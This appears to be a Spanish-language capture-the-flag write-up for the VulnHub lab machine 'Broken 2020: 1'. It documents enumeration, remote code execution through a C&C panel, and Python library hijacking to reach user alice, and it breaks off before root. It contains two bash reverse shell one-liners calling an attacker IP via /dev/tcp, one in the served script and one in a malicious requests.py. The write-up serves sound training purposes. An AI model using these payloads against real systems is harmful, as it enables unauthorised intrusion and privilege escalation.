## Resumen ejecutivo

La máquina expone dos servicios: SSH (puerto 22, OpenSSH 7.9p1 sobre Debian) y HTTP (puerto 80, Apache 2.4.38), que muestra una página de "en mantenimiento". La enumeración de directorios con `gobuster` revela `/cms`, un supuesto gestor de contenidos (TrustMeCMS) aún sin instalar; al interactuar con su interfaz de instalación se obtiene una primera flag y se descubre el subdirectorio `/cms/cc`, que resulta ser un panel de control de estilo C&C (command and control) que solicita una IP y un puerto, y que al completarlos intenta descargar y ejecutar un script remoto por HTTP (comportamiento confirmado interceptando la petición con `netcat`). Aprovechando este comportamiento, se levanta un servidor HTTP local que sirve un archivo malicioso con el nombre exacto solicitado, logrando ejecución remota de código y obteniendo una reverse shell como `www-data`. En la post-explotación se identifica el usuario del sistema `alice` y, en su directorio, una nota de root que menciona un script (`log.py`) para limpiar los logs de Apache; monitoreando los procesos con `pspy` se confirma que ese script se ejecuta periódicamente vía cron como `alice` (delegado desde root), junto a otro script, `check.py`, ejecutado directamente como root. La escalada hacia el usuario `alice` se logra mediante un ataque de *Python library hijacking*: como cron invoca `log.py` con una ruta absoluta, el directorio actual (la propia carpeta `script`) queda al inicio del `sys.path` de Python 2.7, por lo que crear un `requests.py` malicioso en esa carpeta provoca que se ejecute con los privilegios de `alice` en el siguiente ciclo de cron. Ya como `alice`, se descubre una carpeta `backup` y una nota de root que indica que un bot (presumiblemente `check.py`) realiza un `rsync` periódico del directorio indicado en `path.txt` hacia esa carpeta, dejando el resultado con permisos `777` y propietario `www-data:alice` tras la operación (ejecutada por root), lo que sugiere un vector de escalada adicional basado en symlinks o condiciones de carrera sobre ese proceso de backup. La nota está marcada como incompleta y se corta en este punto, antes de documentar la obtención de una shell como root. La dificultad **Fácil** asignada corresponde a la cadena documentada hasta el momento: una RCE sencilla a través de un panel de C&C mal protegido y una técnica directa de *Python library hijacking* para escalar al primer usuario del sistema.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| EuSecuinfo | Broken 2020: 1 | Fácil | VulnHub |

## Hosts discovery (descubrimiento de hosts)

```bash
❯ nmap -sn 192.168.0.0/24 | grep "Nmap scan"
Nmap scan report for 192.168.0.1
Nmap scan report for broken (192.168.0.140)
Nmap scan report for navi (192.168.0.131)
```

## Enumeración

```bash
# Nmap 7.99 scan initiated Fri Jun 19 18:21:12 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.140
Nmap scan report for broken (192.168.0.140)
Host is up, received arp-response (0.00041s latency).
Scanned at 2026-06-19 18:21:12 -04 for 7s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 7e:f3:33:8c:be:0c:ed:d7:0e:c6:67:cc:73:bf:c0:ab (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCjLxAzOIB63B1+32+Ydh90WQ4CSVta8CfwFme5fTtGG0JJOjhpWkX4HIC4+0omocU30dKq0zJTzH1PJTYtyFNoNr0xIl8A9ihGj63/GsyVfp3e1FbLOxlE4dpGiiilrUSsuPOuivKkx759ClV6TskeIxD7h9VOM9jp+xLhFkooAdRsY9Ihh9/PNLjKEkmICvJQmNBwQJg4N9SCpUAVXuP77QKNDPBeYh4VV3LTDRVPdMR04OrpXJeeEE6aWt+UDdGUVtDkTAi6jVQTGdZZaQYb8VcI4VpEjKZV/jfUx2l7ZFbuDOppbZFEM2nO0Z+6mP2YK/cp/iHt2f86sRSWhrad
|   256 ee:ed:74:02:0d:3f:7d:6d:45:aa:ff:f3:3a:d0:1a:d9 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBEXPWMdv3npkoUibAu9cF3upUEsRcio2dSaC8ZpBpS21PBLQqJcHG3ET+ijhgrMYJ1gvFoy+9d9KTjkiUsliaYc=
|   256 d1:18:a9:ef:7f:b6:c8:a9:30:52:c8:e6:b6:ec:64:80 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIENzpO/lIdPENuxkhrx5o1Ll85zmzTHlhJb7jFuSab9E
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Coming Soon
| http-methods: 
|_  Supported Methods: HEAD GET POST OPTIONS
MAC Address: 08:00:27:D6:6B:38 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jun 19 18:21:19 2026 -- 1 IP address (1 host up) scanned in 6.84 seconds

```

| Vector | Servicio (Puerto) | Versión             | Qué permite                          | Qué intentar        | Notas |
| ------ | ----------------- | ------------------- | ------------------------------------- | -------------------- | ----- |
| 1      | ssh (22)          | OpenSSH 7.9p1       | Acceso autenticado a la máquina       | Buscar credenciales |       |
| 2      | http (80)         | Apache httpd 2.4.38 | Gran abanico de vulnerabilidades web  |                      |       |

### HTTP

![](imagenes/1.png)

Al acceder al recurso web expuesto en el puerto 80, podemos ver un mensaje que indica que el sitio se encuentra en mantenimiento

#### Escaneo de gobuster

Durante la fase de enumeración de directorios y archivos usando la herramienta `gobuster`, se pudo identificar los siguientes recursos expuestos:

```bash
images               (Status: 301) [Size: 315] [--> http://192.168.0.140/images/]
index.html           (Status: 200) [Size: 1494]
cms                  (Status: 301) [Size: 312] [--> http://192.168.0.140/cms/]
fonts                (Status: 301) [Size: 314] [--> http://192.168.0.140/fonts/]
server-status        (Status: 403) [Size: 278]
```

Uno de los recursos que resulta más llamativo es el llamado `cms`; al entrar, se observa una interfaz con un botón que dice «install»

![](imagenes/2.png)

Al presionar el botón, la página se actualiza mostrando un hipervínculo que dice «go here»

![](imagenes/3.png)

Al entrar al enlace vinculado al hipervínculo, somos redirigidos a un archivo `index.php` que muestra lo siguiente:

![](imagenes/4.png)

Luego de esto, si recargamos la interfaz con el botón de instalación podemos toparnos con un mensaje que corresponde a una primera flag

![](imagenes/5.png)

Esta flag nos indica que vamos por buen camino, por lo que seguiré auditando el directorio `/cms` en busca de más información

Al enumerar archivos dentro de `/cms` usando gobuster se descubrieron los siguientes archivos:

```bash
cc                   (Status: 301) [Size: 315] [--> http://192.168.0.138/cms/cc/]
index.html           (Status: 200) [Size: 67]
index.html           (Status: 200) [Size: 67]
```

Aquí podemos ver que hay un archivo `cc`, el cual resulta el más llamativo

## Explotación

Al entrar podemos ver lo siguiente

![](imagenes/6.png)

Este panel nos solicita una IP y un puerto para un servicio `C&C`, también conocido como `C2` o servidor `Command and Control`

Al introducir mi IP y un puerto podemos ver que arroja el siguiente error diciendo que no puede encontrar el script

![](imagenes/7.png)

Con este comportamiento en cuenta, decido ponerme en escucha por el puerto 4444 para intentar averiguar qué es lo que hace, esto usando `netcat`

```bash
❯ nc -lvnp 4444                                      
listening on [any] 4444 ...
```

Al momento de ejecutar la acción, podemos ver que esta nos envía una petición por `GET` hacia nuestra máquina solicitando un archivo llamado `2e59f57c36b2f629c395eeea3d5525c2.sh`

```bash
connect to [192.168.152.238] from (UNKNOWN) [192.168.152.34] 46186
GET /2e59f57c36b2f629c395eeea3d5525c2.sh HTTP/1.0
Host: 192.168.152.238:4444
Connection: close
```

Esto nos da la posibilidad de efectuar un `RCE` levantando un servidor local con Python y creando un archivo con el mismo nombre que contenga instrucciones maliciosas.

**En este caso usaré esta vulnerabilidad para entablar una reverse shell de la siguiente manera:**

Lo primero es crear el archivo al que el servidor hace la petición; este contendrá el siguiente contenido:

```bash
bash -c "sh -i >& /dev/tcp/192.168.152.238/4444 0>&1"
```

Luego levanto el servidor local con Python

```bash
❯ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

Me pongo en modo escucha usando `penelope` para recibir la reverse shell

```python
❯ penelope                 
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.152.238 • 172.17.0.1
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
```

Y finalmente ejecuto la instrucción desde la web para que envíe la petición y ejecute el archivo, obteniendo así la shell

```
www-data@broken:/var/www/html/cms/cc$ whoami ; hostname ; hostname -I
www-data
broken
192.168.152.34 
```

## Post Explotación

Al leer el `/etc/passwd`, puedo ver que hay un usuario llamado **alice**, por lo que decido entrar a su directorio de usuario para ver qué contiene.
Dentro de su directorio podemos ver los siguientes archivos:

```bash
-rw-r--r-- 1 alice alice   29 Mar 25  2020 flag.txt
-rw-r--r-- 1 alice alice  141 Mar 25  2020 note.txt
drwxrwxrwx 2 alice alice 4096 Mar 26  2020 script
```

El archivo `note.txt` contiene el siguiente mensaje:

```
Alice, 

Please do not install TrustMeCMS, I need check the source before

PS: I created a script to clear apache log during the tests

root
```

Lo más importante de extraer de aquí es que **root** creó un script para limpiar los logs de Apache, por lo que será en lo que me enfocaré.

Al entrar a la carpeta `script`, puedo ver los siguientes archivos:

```
-rw-r--r-x 1 alice alice   48 Aug 22 22:08 clear.log
-rwxr--r-- 1 alice alice  585 Mar 25  2020 log.py
```

El script `log.py` contiene lo siguiente

```python
#!/usr/bin/python2.7
import requests
import os
import datetime

"""
#Juste in case I want stop this script remotly

r = requests.get("https://pastebin.com/raw/9vzu2CA5")

cmd=str(r.text)
check ="stopit"
if check == cmd :
	os.system('cp /home/alice/script/log.py /home/alice/script/log.bak')

"""


path="/var/log/apache2"
dir = os.listdir(path)
date = str(datetime.datetime.now())
for logfile in dir :
	clear = open(path+"/"+logfile, "w")
	clear.truncate(0)
	clear.close()
logfile = open("/home/alice/script/clear.log","w")
logfile.write("last clear apache log "+date)
logfile.close()
```

Este script, de por sí, no parece llevarnos a nada importante, así que decido usar `pspy` para buscar procesos que estén ejecutándose en segundo plano

Mediante el monitoreo de procesos en tiempo real con `pspy`, se identificó la ejecución automática de tareas programadas vinculadas al servicio `cron`. La captura obtenida fue la siguiente:

```bash
2026/08/22 22:05:01 CMD: UID=0     PID=1098   | /usr/sbin/CRON -f 
2026/08/22 22:05:01 CMD: UID=0     PID=1097   | /usr/sbin/cron -f 
2026/08/22 22:05:01 CMD: UID=0     PID=1099   | /usr/sbin/CRON -f 
2026/08/22 22:05:01 CMD: UID=0     PID=1100   | /usr/sbin/CRON -f 
2026/08/22 22:05:01 CMD: UID=0     PID=1101   | /bin/sh -c python /root/check.py 
2026/08/22 22:05:01 CMD: UID=0     PID=1102   | /bin/sh -c sudo -u alice python /home/alice/script/log.py 
2026/08/22 22:05:01 CMD: UID=1000  PID=1103   | sudo -u alice python /home/alice/script/log.py

```

Del análisis de la salida destacan dos ejecuciones de interés:
* **PID 1101 (`check.py`):** Proceso iniciado directamente por `root` (`UID=0`), el cual invoca el intérprete de comandos `/bin/sh` para ejecutar el script alojado en `/root/check.py`.
* **PID 1102 y 1103 (`log.py`):** Muestra la delegación de privilegios dentro de la tarea programada. La instrucción nace desde `root` (`UID=0`, PID 1102), utilizando `sudo -u alice` para degradar o cambiar el contexto de ejecución hacia el usuario `alice` (`UID=1000`, PID 1103) y procesar el archivo `/home/alice/script/log.py`.

## Escalada de privilegios

### Escalando al usuario `alice`

Luego de pensar un poco sobre cómo proceder, se me ocurrió un `Python Library Hijacking`; esta técnica se basa en abusar de cómo Python busca las librerías. El ataque se produce cuando un atacante crea o modifica una biblioteca en una ruta accesible por el script de Python, de tal manera que, cuando el script la importa, se carga la versión maliciosa en lugar de la legítima.

Lo primero que hice fue verificar el `sys.path`, esta es una lista de carpetas en Python que el programa revisa cuando usas `import` para buscar las librerías:

```bash
www-data@broken:/home/alice/script$ python2.7 -c "import sys; print(sys.path)"
['', '/usr/lib/python2.7', '/usr/lib/python2.7/plat-x86_64-linux-gnu', '/usr/lib/python2.7/lib-tk', '/usr/lib/python2.7/lib-old', '/usr/lib/python2.7/lib-dynload', '/usr/local/lib/python2.7/dist-packages', '/usr/lib/python2.7/dist-packages']
```

Esta salida muestra el orden en que Python busca los módulos, siendo la primera entrada **`''`**, lo que significa el directorio actual. Como `cron` ejecuta el script usando la ruta absoluta, la carpeta `script` se convierte en el directorio actual.

Para escalar privilegios, creé un archivo `requests.py` con el siguiente contenido:

```python
import os
os.system("bash -c 'sh -i >& /dev/tcp/192.168.0.131/7777 0>&1'")
```

Esto nos permitirá ganar acceso como el usuario `alice` ya que el script se ejecuta como este usuario

```
alice@broken:~$ whoami ; hostname ; hostname -I
alice
broken
192.168.0.138
```

Al momento de ganar acceso como el usuario `alice`, se observa que se creó una carpeta nueva en su directorio de usuario con el nombre `backup`:

```bash
drwx------ 2 alice alice 4096 mars  26  2020 backup
```

Esta carpeta cuenta con los siguientes archivos:

```bash
-rw-r--r-- 1 alice alice   27 mars  26  2020 flag.txt
-rw-r--r-- 1 alice alice 2150 août  23 23:19 logbot.log
-rw-r--r-- 1 alice alice  129 mars  26  2020 note.txt
-rw-r--r-- 1 alice alice    0 mars  26  2020 path.txt
```

El archivo `note.txt` contiene el siguiente mensaje para alice:

```
Alice we have been hacked !

Please put the path of the website backup directory in path.txt, my bot will do the rest

thx

root
```

El bot al que se refiere root seguramente sea el script `check.py`, que vimos que se ejecutaba mediante una tarea cron junto a `log.py`; el mensaje indica que debe colocarse la ruta del sitio web en el archivo `path.txt`, y que su bot se encargará del resto.

Con esto en cuenta, decido colocar la carpeta `/tmp` para ver qué es lo que hace:

```
alice@broken:~/backup$ echo "/tmp" >> path.txt 
```

Luego de un minuto, al ejecutarse la tarea cron, veo que ahora en la carpeta `backup` está el directorio `/tmp`.

Al revisar el archivo `logbot.log` veo que se hace un `rsync` de la carpeta colocada en la nota hacia el directorio `backup`

```bash
[INFO] 23:26:01 23/08/2026  : /tmp rsync to /home/alice/backup
[INFO] 23:27:02 23/08/2026  : /tmp rsync to /home/alice/backup
```

Luego de probar algunas cosas, decido volver a ejecutar `pspy` para ver el proceso de `rsync` más a profundidad:

```bash 
2026/08/26 04:19:01 CMD: UID=0     PID=1702   | python /root/backup.py 
2026/08/26 04:19:01 CMD: UID=1000  PID=1703   | python /home/alice/script/log.py 
2026/08/26 04:19:01 CMD: UID=0     PID=1704   | sh -c rsync -a /tmp /home/alice/backup --exclude back --exclude backup.py&& chown -R www-data:alice /home/alice/backup && chmod -R 777 /home/alice/backup  
```
